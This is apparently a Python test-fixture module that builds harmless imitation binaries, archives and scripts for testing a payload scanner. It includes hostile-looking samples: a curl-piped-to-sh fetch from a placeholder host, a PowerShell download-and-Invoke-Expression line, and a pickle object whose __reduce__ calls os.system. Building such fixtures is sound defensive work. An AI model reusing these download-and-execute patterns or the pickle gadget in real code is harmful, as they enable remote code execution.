"""Small, valid-looking payloads for the payload tests. None of them does anything."""

import bz2
import gzip
import io
import lzma
import pickle
import random
import struct
import tarfile
import zipfile
import zlib


def pe(size: int = 1024, dll: bool = False) -> bytes:
    dos = bytearray(0x80)
    dos[:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    header = struct.pack("<HHIIIHH", 0x8664, 3, 0, 0, 0, 240, 0x2022 if dll else 0x22)
    body = bytes(dos) + b"PE\0\0" + header
    return body + bytes(max(0, size - len(body)))


def elf(size: int = 512) -> bytes:
    head = b"\x7fELF" + bytes([2, 1, 1, 0]) + bytes(8)
    head += struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x400000, 64, 0, 0, 64, 56, 1, 64, 0, 0)
    return head + bytes(max(0, size - len(head)))


def macho(size: int = 512) -> bytes:
    head = struct.pack("<IIIIIIII", 0xFEEDFACF, 0x0100000C, 0, 2, 4, 64, 0, 0)
    return head + bytes(max(0, size - len(head)))


def macho_fat(size: int = 512) -> bytes:
    head = struct.pack(">II", 0xCAFEBABE, 2)
    head += struct.pack(">IIIII", 0x01000007, 3, 4096, 100, 12)
    head += struct.pack(">IIIII", 0x0100000C, 0, 8192, 100, 14)
    return head + bytes(max(0, size - len(head)))


def java_class() -> bytes:
    return struct.pack(">IHHH", 0xCAFEBABE, 0, 52, 10) + bytes(64)


def zip_bytes(name: str = "payload.exe", data: bytes = b"x" * 200) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(name, data)
    return buf.getvalue()


def jar_bytes() -> bytes:
    return zip_bytes("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n")


def tar_bytes() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as archive:
        info = tarfile.TarInfo("run.sh")
        info.size = 5
        archive.addfile(info, io.BytesIO(b"hello"))
    return buf.getvalue()


def text(n: int = 4000) -> bytes:
    return (b"some compressible text for the compressors to chew on. " * (n // 50 + 1))[:n]


def gzip_bytes() -> bytes:
    return gzip.compress(text())


def zlib_bytes() -> bytes:
    return zlib.compress(text())


def bz2_bytes() -> bytes:
    return bz2.compress(text())


def xz_bytes() -> bytes:
    return lzma.compress(text())


def sevenzip() -> bytes:
    tail = bytes(20)
    return b"7z\xbc\xaf\x27\x1c\x00\x04" + struct.pack("<I", zlib.crc32(tail)) + tail + bytes(100)


def rar4() -> bytes:
    return b"Rar!\x1a\x07\x00" + bytes(100)


def rar5() -> bytes:
    return b"Rar!\x1a\x07\x01\x00" + bytes(100)


def shell_script() -> bytes:
    return b"#!/bin/sh\ncurl -s http://example.invalid/a | sh\n"


def python_script() -> bytes:
    return b"import os\nos.system('echo hi')\nexec(open('x').read())\n"


def powershell_script() -> bytes:
    return (
        b"powershell -enc SQBFAFgA\n"
        b"Invoke-Expression (New-Object Net.WebClient).DownloadString('x')\n"
    )


class _Boom:
    def __reduce__(self):
        import os

        return (os.system, ("echo hi",))


def pickle_bytes(dangerous: bool = False) -> bytes:
    value = _Boom() if dangerous else {"weights": [1, 2, 3], "name": "x" * 40}
    return pickle.dumps(value, protocol=4)


def random_bytes(n: int, seed: int = 1) -> bytes:
    return random.Random(seed).randbytes(n)
